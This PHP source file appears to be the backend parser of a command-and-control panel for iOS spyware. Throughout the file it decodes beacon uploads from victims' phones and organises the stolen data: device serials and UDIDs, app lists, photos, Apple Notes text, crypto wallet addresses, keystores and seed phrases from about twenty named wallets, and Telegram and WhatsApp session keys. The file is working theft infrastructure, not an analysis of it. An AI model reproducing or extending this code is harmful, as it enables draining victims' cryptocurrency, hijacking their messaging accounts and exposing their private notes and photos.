<?php
declare(strict_types=1);

/**
 * Coruna 通道字段（/a /u /event /ub /uj /us）。
 * 与 admin/app/service/CorunaParse.php 保持同步。
 */
final class CorunaParse
{
    public const WALLET_LETTERS = [
        'a' => 'MetaMask', 'a1' => 'MetaMask',
        'b' => 'imToken', 'b2' => 'imToken',
        'c' => 'TronLink', 'c3' => 'TronLink',
        'd' => 'Trust', 'd4' => 'Trust',
        'e' => 'Coinbase', 'e5' => 'Coinbase',
        'f' => 'Bitget', 'f6' => 'Bitget',
        'g' => 'Tonkeeper', 'g7' => 'Tonkeeper',
        'h' => 'Uniswap', 'h8' => 'Uniswap',
        'i' => 'Phantom', 'i9' => 'Phantom',
        'j' => 'MyTonWallet', 'j10' => 'MyTonWallet',
        'k' => 'Exodus', 'k11' => 'Exodus',
        'l' => 'Ronin', 'l12' => 'Ronin',
        'm' => 'Krystal', 'm13' => 'Krystal',
        'n' => 'Tonhub', 'n14' => 'Tonhub',
        'p' => 'GlobalWallet', 'p16' => 'GlobalWallet',
        'q' => 'Coin98', 'q17' => 'Coin98',
        'r' => 'Bitpie', 'r18' => 'Bitpie',
        's' => 'Solflare', 's19' => 'Solflare',
        't' => 'OKX', 't20' => 'OKX',
        'tg' => 'Telegram',
        'wap' => 'WhatsApp',
    ];

    /** @return array{machine:string,ios_version:string,build_version:string,hostname:string,device_name:string,extra:array<string,mixed>} */
    public static function extractInfo(array $decoded): array
    {
        $di = [];
        if (isset($decoded['device_info']) && is_array($decoded['device_info'])) {
            $di = $decoded['device_info'];
        }
        $info = [];
        if (isset($decoded['deviceInfo']) && is_array($decoded['deviceInfo'])) {
            $info = $decoded['deviceInfo'];
        }
        $sv = [];
        if (isset($decoded['systemVersion']) && is_array($decoded['systemVersion'])) {
            $sv = $decoded['systemVersion'];
        }
        $ib = [];
        if (isset($decoded['i']) && is_array($decoded['i'])) {
            $ib = $decoded['i'];
        }

        $machine = self::firstNonEmpty([
            $di['machine'] ?? null,
            self::machineOrEmpty($decoded['machine'] ?? null),
            $info['productType'] ?? null,
            self::machineOrEmpty($decoded['m'] ?? null),
        ]);
        $ios = self::firstNonEmpty([
            $di['ios_version'] ?? null,
            $decoded['ios_version'] ?? null,
            $info['productVersion'] ?? null,
            $sv['ProductVersion'] ?? null,
            $decoded['pv'] ?? null,
            self::iosOrEmpty($decoded['v'] ?? null),
        ]);
        $build = self::firstNonEmpty([
            $di['build_version'] ?? null,
            $decoded['build_version'] ?? null,
            $info['buildVersion'] ?? null,
            $sv['ProductBuildVersion'] ?? null,
            $ib['b'] ?? null,
            $ib['p'] ?? null,
        ]);
        $host = self::firstNonEmpty([
            $di['hostname'] ?? null,
            $decoded['hostname'] ?? null,
            $decoded['deviceName'] ?? null,
            $di['nodename'] ?? null,
        ]);
        $name = self::firstNonEmpty([
            $decoded['deviceName'] ?? null,
            $di['nodename'] ?? null,
            $decoded['deviceModel'] ?? null,
        ]);

        $extra = [];
        foreach ([
            'sysname', 'release', 'version', 'arch', 'kern_version', 'channel_code',
            'language', 'timezone', 'totalGB', 'regionCode', 'kernVersion',
            'jbsdk_version', 'et', 'deviceModel', 'hardwareModel',
        ] as $k) {
            $v = $di[$k] ?? $info[$k] ?? $decoded[$k] ?? null;
            if ($v !== null && $v !== '' && !is_array($v)) {
                $extra[$k] = $v;
            }
        }
        if (!empty($info['hardwareModel'])) {
            $extra['hardwareModel'] = $info['hardwareModel'];
        }
        if (!empty($info['kernelRelease'])) {
            $extra['kernelRelease'] = $info['kernelRelease'];
        }
        $hw = self::hwIds($decoded);
        foreach ($hw as $k => $v) {
            $extra[$k] = $v;
        }

        return [
            'machine' => $machine,
            'ios_version' => $ios,
            'build_version' => $build,
            'hostname' => $host,
            'device_name' => $name,
            'extra' => $extra,
        ];
    }

    /** @return array{serial?:string,udid?:string,hw?:string} */
    public static function hwIds(array $decoded): array
    {
        $info = isset($decoded['deviceInfo']) && is_array($decoded['deviceInfo']) ? $decoded['deviceInfo'] : [];
        $out = [];
        $serial = self::firstNonEmpty([
            $decoded['s'] ?? null,
            $decoded['d2'] ?? null,
            $decoded['serial'] ?? null,
            $info['serialId'] ?? null,
        ]);
        $udid = self::firstNonEmpty([
            $decoded['u'] ?? null,
            $decoded['d1'] ?? null,
            $decoded['d3'] ?? null,
            $decoded['unique'] ?? null,
            $decoded['ecid'] ?? null,
            $info['uniqueId'] ?? null,
            $info['ecid'] ?? null,
        ]);
        $hw = self::firstNonEmpty([$decoded['d'] ?? null, $decoded['f'] ?? null]);
        if ($serial !== '' && !self::looksLikeUuid($serial)) {
            $out['serial'] = $serial;
        }
        if ($udid !== '') {
            $out['udid'] = $udid;
        }
        if ($hw !== '') {
            $out['hw'] = strtoupper($hw);
        }
        return $out;
    }

    /** @return list<array<string,mixed>> */
    public static function appList(array $decoded): array
    {
        $apps = $decoded['apps'] ?? $decoded['al'] ?? $decoded['list'] ?? [];
        if (!is_array($apps)) {
            return [];
        }
        $out = [];
        foreach ($apps as $app) {
            if (!is_array($app)) {
                continue;
            }
            $bundle = (string) ($app['bundleId'] ?? $app['bundle_id'] ?? $app['id'] ?? '');
            if ($bundle === '' && isset($app['b']) && is_string($app['b']) && str_contains($app['b'], '.')) {
                $bundle = $app['b'];
            }
            if ($bundle === '') {
                continue;
            }
            $app['bundleId'] = $bundle;
            $app['name'] = (string) ($app['name'] ?? $app['appName'] ?? $app['a'] ?? '');
            $app['version'] = (string) ($app['version'] ?? $app['v'] ?? '');
            $out[] = $app;
        }
        return $out;
    }

    /** result.filename → apps / photos / notes；其它（如 version.json）返回空。 */
    public static function resultFilenameKind(string $filename): string
    {
        $fn = strtolower(basename(str_replace('\\', '/', $filename)));
        return match ($fn) {
            'app_list.json' => 'apps',
            'photo_scan.json', 'photos_summary.json' => 'photos',
            'memo_scan.json' => 'notes',
            default => '',
        };
    }

    /** filename + category 一起判断；图片原名走 photos，NoteStore 走 notes。 */
    public static function resultKind(string $filename, string $category = ''): string
    {
        $byName = self::resultFilenameKind($filename);
        if ($byName !== '') {
            return $byName;
        }
        $cat = strtolower(trim($category));
        if ($cat === 'photos') {
            return 'photos';
        }
        if ($cat === 'memo_db') {
            return 'notes';
        }
        $ext = strtolower(pathinfo($filename, PATHINFO_EXTENSION));
        if (in_array($ext, ['jpg', 'jpeg', 'png', 'gif', 'webp', 'heic'], true)) {
            return 'photos';
        }
        return '';
    }

    public static function resultBinary(array $decoded, string $rawDir = ''): string
    {
        $rawDir = rtrim($rawDir, '/\\');
        if ($rawDir !== '') {
            foreach (['payload.bin', 'payload.decoded'] as $name) {
                $p = $rawDir . DIRECTORY_SEPARATOR . $name;
                if (is_file($p) && filesize($p) > 0) {
                    return (string) file_get_contents($p);
                }
            }
        }
        $data = (string) ($decoded['data'] ?? '');
        if ($data === '') {
            return '';
        }
        $dec = base64_decode($data, true);
        return $dec !== false ? $dec : '';
    }

    /**
     * 从 NoteStore.sqlite（旁边可有 -wal/-shm）抽出备忘录。
     * @return list<array{id:string,title:string,snippet:string,mod:string}>
     */
    public static function parseNoteStore(string $dbPath): array
    {
        if ($dbPath === '' || !is_file($dbPath) || !in_array('sqlite', PDO::getAvailableDrivers(), true)) {
            return [];
        }
        try {
            $pdo = new PDO('sqlite:' . $dbPath, null, null, [
                PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,
            ]);
            $sql = "SELECT o.ZIDENTIFIER AS id, o.ZTITLE1 AS title,
                           COALESCE(NULLIF(o.ZSNIPPET,''), NULLIF(o.ZWIDGETSNIPPET,''), '') AS snippet,
                           o.ZMODIFICATIONDATE1 AS mod, d.ZDATA AS zdata
                    FROM ZICCLOUDSYNCINGOBJECT o
                    LEFT JOIN ZICNOTEDATA d ON d.Z_PK = o.ZNOTEDATA
                    WHERE IFNULL(o.ZMARKEDFORDELETION,0)=0
                      AND o.ZTITLE1 IS NOT NULL AND o.ZTITLE1 <> ''";
            $rows = $pdo->query($sql)->fetchAll(PDO::FETCH_ASSOC) ?: [];
        } catch (Throwable $e) {
            return [];
        }
        $out = [];
        foreach ($rows as $row) {
            $id = (string) ($row['id'] ?? '');
            if ($id === '') {
                continue;
            }
            $title = (string) ($row['title'] ?? '');
            $snippet = (string) ($row['snippet'] ?? '');
            $plain = self::notePlainFromZdata((string) ($row['zdata'] ?? ''));
            if ($snippet === '' && $plain !== '' && $plain !== $title) {
                $snippet = $plain;
            } elseif ($plain !== '' && mb_strlen($plain) > mb_strlen($snippet) && $plain !== $title) {
                $snippet = $plain;
            }
            if ($snippet === '') {
                $snippet = $title;
            }
            $mod = '';
            if ($row['mod'] !== null && $row['mod'] !== '') {
                $mod = date('Y-m-d H:i:s', (int) ((float) $row['mod'] + 978307200));
            }
            $out[] = [
                'id' => $id,
                'title' => $title,
                'snippet' => $snippet,
                'mod' => $mod,
            ];
        }
        return $out;
    }

    private static function notePlainFromZdata(string $zdata): string
    {
        if ($zdata === '') {
            return '';
        }
        $raw = $zdata;
        if (strncmp($zdata, "\x1f\x8b", 2) === 0) {
            $dec = @gzdecode($zdata);
            if (is_string($dec) && $dec !== '') {
                $raw = $dec;
            }
        }
        $runs = [];
        $buf = '';
        $n = strlen($raw);
        $i = 0;
        while ($i < $n) {
            $c = ord($raw[$i]);
            $take = 0;
            if ($c >= 0x20 && $c <= 0x7E) {
                $take = 1;
            } elseif (($c & 0xE0) === 0xC0 && $i + 1 < $n && (ord($raw[$i + 1]) & 0xC0) === 0x80) {
                $take = 2;
            } elseif (($c & 0xF0) === 0xE0 && $i + 2 < $n && (ord($raw[$i + 1]) & 0xC0) === 0x80 && (ord($raw[$i + 2]) & 0xC0) === 0x80) {
                $take = 3;
            } elseif (($c & 0xF8) === 0xF0 && $i + 3 < $n && (ord($raw[$i + 1]) & 0xC0) === 0x80 && (ord($raw[$i + 2]) & 0xC0) === 0x80 && (ord($raw[$i + 3]) & 0xC0) === 0x80) {
                $take = 4;
            }
            if ($take > 0) {
                $buf .= substr($raw, $i, $take);
                $i += $take;
                continue;
            }
            if (self::isUsefulNoteRun($buf)) {
                $runs[] = $buf;
            }
            $buf = '';
            $i++;
        }
        if (self::isUsefulNoteRun($buf)) {
            $runs[] = $buf;
        }
        $runs = array_values(array_unique($runs));
        usort($runs, static fn (string $a, string $b): int => mb_strlen($b) <=> mb_strlen($a));
        return trim(implode("\n", array_slice($runs, 0, 4)));
    }

    private static function isUsefulNoteRun(string $buf): bool
    {
        if (strlen($buf) < 2 || !mb_check_encoding($buf, 'UTF-8')) {
            return false;
        }
        if (preg_match('/\p{Han}/u', $buf)) {
            return mb_strlen($buf) >= 2;
        }
        if (!preg_match('/[A-Za-z]{4,}/', $buf)) {
            return false;
        }
        $letters = preg_match_all('/[A-Za-z]/', $buf);
        return $letters >= 4 && ($letters / max(strlen($buf), 1) >= 0.7);
    }

    /** 解开 /result 的 data（base64）或 raw_dir/payload.bin 里的 JSON。 */
    public static function decodeResultData(array $decoded, string $rawDir = ''): array
    {
        $blobs = [];
        if ($rawDir !== '') {
            foreach (['payload.decoded', 'payload.bin'] as $name) {
                $p = rtrim($rawDir, '/\\') . DIRECTORY_SEPARATOR . $name;
                if (is_file($p)) {
                    $blobs[] = (string) file_get_contents($p);
                }
            }
        }
        $data = (string) ($decoded['data'] ?? '');
        if ($data !== '') {
            $dec = base64_decode($data, true);
            $blobs[] = $dec !== false ? $dec : $data;
        }
        foreach ($blobs as $raw) {
            $raw = trim((string) $raw);
            if ($raw === '' || ($raw[0] !== '{' && $raw[0] !== '[')) {
                continue;
            }
            $j = json_decode($raw, true);
            if (is_array($j)) {
                return $j;
            }
        }
        return [];
    }

    public static function walletName(array $decoded): string
    {
        $code = strtolower(trim((string) ($decoded['a'] ?? '')));
        if ($code !== '' && isset(self::WALLET_LETTERS[$code])) {
            return self::WALLET_LETTERS[$code];
        }
        if ($code !== '' && preg_match('/^([a-z]+)\d+$/', $code, $m) && isset(self::WALLET_LETTERS[$m[1]])) {
            return self::WALLET_LETTERS[$m[1]];
        }
        $name = (string) ($decoded['wallet_name'] ?? $decoded['name'] ?? $decoded['wallet'] ?? '');
        return $name !== '' ? $name : ($code !== '' ? $code : 'unknown');
    }

    /** @return list<array<string,mixed>> */
    public static function parseUbAccounts(array $decoded): array
    {
        $items = array_values(array_merge(self::parseAdList($decoded), self::parseBaAccounts($decoded)));
        $key = self::addressGroupKey($items);
        foreach ($items as &$item) {
            $item['group_key'] = $key;
        }
        unset($item);
        return $items;
    }

    /** 一次 ad/ba 里的地址集合 = 一个钱包；集合不同才是另一个。 */
    public static function addressGroupKey(array $items): string
    {
        $addrs = [];
        foreach ($items as $it) {
            $a = strtolower(trim((string) ($it['address'] ?? '')));
            if ($a !== '') {
                $addrs[] = $a;
            }
        }
        $addrs = array_values(array_unique($addrs));
        sort($addrs);
        if ($addrs === []) {
            return '';
        }
        return substr(sha1(implode('|', $addrs)), 0, 16);
    }

    /** @return list<array<string,mixed>> */
    private static function parseAdList(array $decoded): array
    {
        $raw = $decoded['ad'] ?? $decoded['accounts'] ?? $decoded['list'] ?? null;
        if (is_string($raw)) {
            $raw = json_decode($raw, true);
        }
        if (!is_array($raw)) {
            return [];
        }
        if (!array_is_list($raw)) {
            $raw = [$raw];
        }
        $name = self::walletName($decoded);
        $out = [];
        foreach ($raw as $row) {
            if (!is_array($row)) {
                continue;
            }
            $addr = (string) ($row['address'] ?? $row['addr'] ?? '');
            if ($addr === '') {
                continue;
            }
            $path = (string) ($row['mnemonicPath'] ?? $row['derivationPath'] ?? '');
            $out[] = [
                'wallet_name' => $name,
                'address' => $addr,
                'balance' => (string) ($row['totalCoin'] ?? $row['balance'] ?? $row['amount'] ?? ''),
                'symbol' => self::inferSymbol($addr, $path),
                'mnemonicPath' => $path,
                'module' => (string) ($decoded['a'] ?? ''),
            ];
        }
        return $out;
    }

    /** MetaMask /ub：ba = accountsByChainId JSON 字符串 */
    /** @return list<array<string,mixed>> */
    private static function parseBaAccounts(array $decoded): array
    {
        $raw = $decoded['ba'] ?? null;
        if (is_string($raw)) {
            $raw = json_decode($raw, true);
        }
        if (!is_array($raw)) {
            return [];
        }
        $byChain = $raw['accountsByChainId'] ?? null;
        if (!is_array($byChain)) {
            return [];
        }
        $name = self::walletName($decoded);
        $byAddr = [];
        foreach ($byChain as $chainId => $accounts) {
            if (!is_array($accounts)) {
                continue;
            }
            foreach ($accounts as $addr => $info) {
                $addr = (string) $addr;
                if ($addr === '') {
                    continue;
                }
                $info = is_array($info) ? $info : [];
                $bal = self::hexAmount((string) ($info['balance'] ?? ''));
                if (!isset($byAddr[$addr])) {
                    $byAddr[$addr] = [
                        'wallet_name' => $name,
                        'address' => $addr,
                        'balance' => $bal,
                        'symbol' => self::inferSymbol($addr, ''),
                        'module' => (string) ($decoded['a'] ?? ''),
                        'chains' => [],
                    ];
                }
                $byAddr[$addr]['chains'][(string) $chainId] = $bal;
            }
        }
        return array_values($byAddr);
    }

    private static function hexAmount(string $v): string
    {
        if ($v === '') {
            return '';
        }
        if (preg_match('/^0x[0-9a-fA-F]+$/', $v)) {
            if (preg_match('/^0x0+$/', $v)) {
                return '0';
            }
            $dec = hexdec($v);
            return is_int($dec) || is_float($dec) ? (string) $dec : $v;
        }
        return $v;
    }

    /** @return array<string,mixed>|null */
    public static function parseUj(array $decoded): ?array
    {
        $raw = $decoded['result'] ?? null;
        $ks = is_string($raw) ? json_decode($raw, true) : (is_array($raw) ? $raw : null);
        if (!is_array($ks)) {
            return null;
        }
        $addr = (string) ($ks['address'] ?? '');
        $path = (string) ($ks['derivationPath'] ?? $ks['mnemonicPath'] ?? '');
        return [
            'wallet_name' => self::walletName($decoded),
            'address' => $addr,
            'symbol' => self::inferSymbol($addr, $path),
            'keystore' => $ks,
            'keystore_type' => (string) ($ks['type'] ?? ''),
            'mnemonicPath' => $path,
            'module' => (string) ($decoded['a'] ?? ''),
        ];
    }

    /** @return array<string,mixed>|null */
    public static function parseUs(array $decoded): ?array
    {
        $mn = trim((string) ($decoded['result'] ?? $decoded['mnemonic'] ?? $decoded['seed'] ?? ''));
        if ($mn === '' || str_starts_with($mn, '{')) {
            return null;
        }
        return [
            'wallet_name' => self::walletName($decoded),
            'mnemonic' => $mn,
            'module' => (string) ($decoded['a'] ?? ''),
        ];
    }

    public static function inferSymbol(string $addr, string $path): string
    {
        if (str_contains($path, "195'") || str_contains($path, "195/")) {
            return 'TRX';
        }
        if (str_contains($path, "501'") || str_contains($path, "501/")) {
            return 'SOL';
        }
        if (str_contains($path, "607'") || str_contains($path, "607/")) {
            return 'TON';
        }
        if (str_contains($path, "60'") || str_contains($path, "60/")) {
            return 'ETH';
        }
        if (str_starts_with($addr, 'T') && strlen($addr) >= 30) {
            return 'TRX';
        }
        if (str_starts_with($addr, '0x')) {
            return 'ETH';
        }
        if (preg_match('/^41[0-9a-fA-F]{40}$/', $addr)) {
            return 'TRX';
        }
        return '';
    }

    private static function machineOrEmpty(mixed $v): string
    {
        $s = is_string($v) ? $v : '';
        if ($s !== '' && preg_match('/^(iPhone|iPad|iPod)/i', $s)) {
            return $s;
        }
        return '';
    }

    private static function iosOrEmpty(mixed $v): string
    {
        $s = is_string($v) ? $v : '';
        if ($s !== '' && preg_match('/^\d+\.\d+/', $s)) {
            return $s;
        }
        return '';
    }

    private static function looksLikeUuid(string $s): bool
    {
        return (bool) preg_match('/^[0-9A-Fa-f-]{20,}$/', $s);
    }

    /** @param list<mixed> $vals */
    private static function firstNonEmpty(array $vals): string
    {
        foreach ($vals as $v) {
            if (is_string($v) && trim($v) !== '') {
                return trim($v);
            }
        }
        return '';
    }

    /** @return array<string,string> */
    public static function channelMap(): array
    {
        if (defined('CHANNEL_MAP')) {
            $map = json_decode((string) CHANNEL_MAP, true);
            if (is_array($map)) {
                return $map;
            }
        }
        return [];
    }

    public static function pickChannelSeed(array $decoded): string
    {
        foreach (['c', 'channel', 'channel_seed', 'dga_seed'] as $key) {
            if (!empty($decoded[$key]) && is_string($decoded[$key]) && preg_match('/^[a-f0-9]{32}$/i', trim($decoded[$key]))) {
                return strtolower(trim($decoded[$key]));
            }
        }
        return '';
    }

    /** @param array<string,mixed> $decoded @param array<string,mixed> $headers */
    public static function pickChannelName(array $decoded, array $headers = []): string
    {
        if (!empty($decoded['jbsdk_version']) && is_string($decoded['jbsdk_version'])) {
            $v = trim($decoded['jbsdk_version']);
            if ($v !== '' && !preg_match('/^[a-f0-9]{32}$/i', $v)) {
                return $v;
            }
        }
        foreach (['sdkv', 'ver'] as $key) {
            $v = $headers[$key] ?? null;
            if (is_string($v) && trim($v) !== '' && !preg_match('/^[a-f0-9]{32}$/i', trim($v))) {
                return trim($v);
            }
        }
        // 业务渠道名：任一非 seed 字段命中即可；优先 channel_name，其次 channel_code（DarkSword beacon 常用后者）。
        foreach (['channel_name', 'channelName', 'channelCode', 'channel_code', 'biz_channel'] as $key) {
            if (!empty($decoded[$key]) && is_string($decoded[$key]) && !preg_match('/^[a-f0-9]{32}$/i', trim($decoded[$key]))) {
                return trim($decoded[$key]);
            }
        }
        foreach (['device_info', 'deviceInfo'] as $wrap) {
            if (!isset($decoded[$wrap]) || !is_array($decoded[$wrap])) {
                continue;
            }
            foreach (['channel_name', 'channelName', 'channelCode', 'channel_code'] as $key) {
                $v = $decoded[$wrap][$key] ?? null;
                if (is_string($v) && $v !== '' && !preg_match('/^[a-f0-9]{32}$/i', trim($v))) {
                    return trim($v);
                }
            }
        }
        $seed = self::pickChannelSeed($decoded);
        if ($seed !== '' && isset(self::channelMap()[$seed])) {
            return (string) self::channelMap()[$seed];
        }
        return '';
    }

    /** @param array<string,mixed> $decoded */
    public static function enrichDecoded(array $decoded, string $channelName): array
    {
        $name = trim($channelName);
        if ($name === '') {
            return $decoded;
        }
        $existing = trim((string) ($decoded['channel_name'] ?? ''));
        if ($existing === '' || preg_match('/^[a-f0-9]{32}$/i', $existing)) {
            $decoded['channel_name'] = $name;
        }
        return $decoded;
    }

    /** @return array<string,mixed> */
    public static function parseWhatsappInner(array $decoded): array
    {
        $raw = $decoded['data'] ?? $decoded['payload'] ?? null;
        if (!is_string($raw) || trim($raw) === '') {
            return [];
        }
        $inner = json_decode($raw, true);
        return is_array($inner) ? $inner : [];
    }

    /** @return array{user_id:string,nickname:string,has_db:int,has_state:int,has_key:int,device_key:string} */
    public static function socialMeta(string $channel, array $decoded): array
    {
        $meta = [
            'user_id' => '',
            'nickname' => '',
            'has_db' => 0,
            'has_state' => 0,
            'has_key' => 0,
            'device_key' => '',
        ];
        if ($channel === 'tg_t') {
            $meta['user_id'] = self::firstNonEmpty([$decoded['user_id'] ?? null]);
            $meta['has_db'] = !empty($decoded['db_sqlite']) ? 1 : 0;
            $meta['has_state'] = !empty($decoded['state']) ? 1 : 0;
            $meta['has_key'] = ($meta['has_db'] || $meta['has_state']) ? 1 : 0;
            $meta['device_key'] = self::firstNonEmpty([
                $decoded['ecid'] ?? null,
                $decoded['unique'] ?? null,
                $decoded['serial'] ?? null,
            ]);
        } elseif ($channel === 'wp_t') {
            $inner = self::parseWhatsappInner($decoded);
            $meta['user_id'] = self::firstNonEmpty([
                $decoded['account'] ?? null,
                $decoded['phone'] ?? null,
                $decoded['user_id'] ?? null,
                $inner['userId'] ?? null,
            ]);
            $meta['nickname'] = self::firstNonEmpty([$inner['nickname'] ?? null, $decoded['nickname'] ?? null]);
            $pks = $inner['phoneKeyStore'] ?? null;
            $hasPks = is_string($pks) ? trim($pks) !== '' : (is_array($pks) && $pks !== []);
            $hasStatic = self::firstNonEmpty([$inner['clientStaticKeypairBase64'] ?? null]) !== '';
            $meta['has_key'] = ($hasPks || $hasStatic) ? 1 : 0;
            $meta['has_db'] = !empty($decoded['db_sqlite']) || !empty($decoded['database']) || $hasPks ? 1 : 0;
            $meta['has_state'] = $meta['has_key'];
            $meta['device_key'] = self::firstNonEmpty([
                $decoded['ecid'] ?? null,
                $decoded['unique'] ?? null,
                $decoded['serial'] ?? null,
            ]);
        }
        return $meta;
    }

    /** @param array<string,mixed> $decoded */
    public static function socialSnippet(string $channel, array $decoded): string
    {
        if ($channel === 'tg_t') {
            $data = $decoded['telegram-data'] ?? $decoded['telegram_data'] ?? null;
            if (is_string($data) && $data !== '') {
                return 'telegram-data: ' . strlen($data) . ' bytes';
            }
            if (is_array($data)) {
                return 'telegram-data: ' . count($data) . ' items';
            }
            return 'telegram upload';
        }
        if ($channel === 'wp_t') {
            $ver = self::firstNonEmpty([
                $decoded['whatsappVersion'] ?? null,
                $decoded['whatsapp_version'] ?? null,
            ]);
            $at = self::firstNonEmpty([$decoded['upload_time'] ?? null, $decoded['uploadTime'] ?? null]);
            $parts = array_filter(['WhatsApp', $ver !== '' ? 'v' . $ver : '', $at]);
            return $parts !== [] ? implode(' · ', $parts) : 'whatsapp upload';
        }
        return '';
    }

    /** @param array<string,mixed> $decoded */
    public static function socialShrink(array $decoded, int $max = 8192): array
    {
        $out = $decoded;
        foreach (['telegram-data', 'telegram_data', 'uploadTokenRandomBytes', 'data', 'payload'] as $key) {
            if (!isset($out[$key]) || !is_string($out[$key]) || strlen($out[$key]) <= $max) {
                continue;
            }
            $out[$key] = '[truncated len=' . strlen($out[$key]) . ']';
        }
        return $out;
    }
}
